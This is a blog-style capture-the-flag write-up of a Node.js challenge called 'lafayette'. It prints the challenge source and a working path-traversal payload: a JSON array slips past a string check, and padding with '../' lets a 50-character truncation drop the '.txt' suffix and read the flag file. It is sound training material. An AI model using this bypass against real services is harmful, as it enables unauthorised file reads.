---
title: "How I found my first vulnerability in Open source software"
date: 2026-08-17
tags: [Security, White-box, Code, Review, Open-source, analysis]
---

Hi, Today i'm going to talk about a CTF I solves on **app.cyber-edu.co** named *lafayette*.
Link [here](https://app.cyber-edu.co/challenges/9e662af2-9b0d-473d-9f12-e770b6ec403c?tenant=cyberedu)

Upon inspecting the challange you will see a zip folder, download it and extract it and you should be able to see these files:

![](../../assets/images/files.png)

Now you are suppost to build the docker image and run it. Upon running it you will leave it open and connect to your local IP and port. You can do so with `docker build -t lafayette .`

After building it we need to run it with:
```bash
docker run --rm -p 4444:4444 --name lafayette lafayette
```

Okay nice, what we need to do now is connect to it and see if it works.

![](../../assets/images/lafayette-image.png)

Okay great, but when I extracted the files a Javascript file caught my eye:

```javascript
const fs = require("fs");
const { exec } = require("child_process");
const path = require("path");
const readline = require("readline");

const rl = readline.createInterface({
  input: process.stdin,
  output: process.stdout,
});

// Function to execute the lafayette.txt printf command
function displayLafayette() {
  return new Promise((resolve, reject) => {
    exec('printf "$(cat lafayette.txt)"', (error, stdout, stderr) => {
      if (error) {
        reject(error);
        return;
      }
      resolve(stdout);
    });
  });
}

// Load attacks from JSON file
function loadAttacks() {
  try {
    const data = fs.readFileSync(path.join(__dirname, "attacks.json"), "utf8");
    return JSON.parse(data);
  } catch (err) {
    console.error("Error loading attacks:", err);
    return { attacks: [] };
  }
}

// Show main menu
function showMainMenu() {
  console.log("\n===== Lafayette Attack System =====");
  console.log("1. Create attack (unimplemented)");
  console.log("2. Get current attacks");
  console.log("3. Quit");
  rl.question("\nEnter your choice: ", (input) => {
    let parsedInput = "NaN";
    try {
      parsedInput = JSON.parse(input);
    } catch (_) {}
    handleUserInput(parsedInput);
  });
}

// Handle user input
function handleUserInput(input) {
  switch (input) {
    case 1:
      console.log("Sorry, attack creation is not implemented yet.");
      showMainMenu();
      break;

    case 2:
      listAttacks();
      break;

    case 3:
      console.log("Au revoir! Closing connection.");
      rl.close();
      break;

    default:
      console.log("Invalid option. Please try again.");
      showMainMenu();
  }
}

// List all available attacks
function listAttacks() {
  const attacks = loadAttacks();
  console.log("\n===== Available Attacks =====");

  if (attacks.attacks.length === 0) {
    console.log("No attacks available.");
  } else {
    attacks.attacks.forEach((attack) => {
      console.log(`ID: ${attack.id} - ${attack.name}`);
    });
  }

  promptForAttackId();
}

// Prompt for attack ID
function promptForAttackId() {
  rl.question("\nEnter attack ID to view details: ", (input) => {
    let parsedInput = "NaN";
    try {
      parsedInput = JSON.parse(input);
      if (typeof parsedInput === "number") {
        parsedInput = parsedInput.toString();
      }
    } catch (_) {
      parsedInput = input;
    }
    getAttackById(parsedInput);
  });
}

// Get attack by ID
function getAttackById(id) {
  if (id.includes("..") || id.includes("/")) {
    console.log("Why are you sneaky? Just because Lafayette was sneaky?");
    showMainMenu();
    return;
  }

  // Check if ID is part of attacks.json
  const attacks = loadAttacks();
  const attack = attacks.attacks.find((attack) => eval(attack.regex).test(id));
  if (!attack) {
    console.log(`Attack with ID ${id} not found.`);
    showMainMenu();
    return;
  }

  try {
    let attackFilePath = path.join("attacks", id + ".txt");
    attackFilePath = attackFilePath.slice(0, 50);
    console.log(`Attack file path: ${attackFilePath}`);
    let attackDescription = fs.readFileSync(attackFilePath, "utf8");

    console.log(`\nAttack details:`);
    console.log(`Description: ${attackDescription}\n`);
  } catch (error) {
    console.error(`Error retrieving attack details for ID: ${id}`);
  }

  showMainMenu();
}

// Start the program
(async function start() {
  try {
    const art = await displayLafayette();
    console.log(art + "\n");
  } catch (err) {
    console.error("Error displaying Lafayette art:", err);
    console.log("Error displaying Lafayette art\n");
  }
  showMainMenu();
})();
```

From this function I knew we are dealing with path traversal here:

```javascript
// Get attack by ID
function getAttackById(id) {
  if (id.includes("..") || id.includes("/")) {
    console.log("Why are you sneaky? Just because Lafayette was sneaky?");
    showMainMenu();
    return;
  }
}
```

Now the main problem with this function is that is looking for a *string* containing one of those 2 elements. But ID is an array containing one string element.

Now if you input a 4 it's gonna look more like this `["4"]` and if you put something like "../../" it's gonna look more like this `["../.."]` okay all and good.

The next puzzle piece is this code around line 123-124:

```javascript
let attackFilePath = path.join("attacks", id + ".txt");
    attackFilePath = attackFilePath.slice(0, 50);
```

What this does it appends .txt for the ad and slices the string to be only 50.

## Forming the payload

so with the following information we can form the following payload:

```javascript
["4\n/../../../../../../../../../../../../../../../../flag.ctf"]
```

What this does is enter a ID for the post being retrieved in `/attacks` it then created a new-line charachter (\n) to escape the `getAttackById(id)` function, since it doesn't matter how many points and backslashes you add since it's gonna be the same root directory, we add them up to **50** charachters to reach the limit out outputting the context of flag.ctf so `attackFilePath` slices the .txt, showing us the content of flag.ctf

![](../../assets/images/flag-lafa-image.png)

Peace out!
2lazy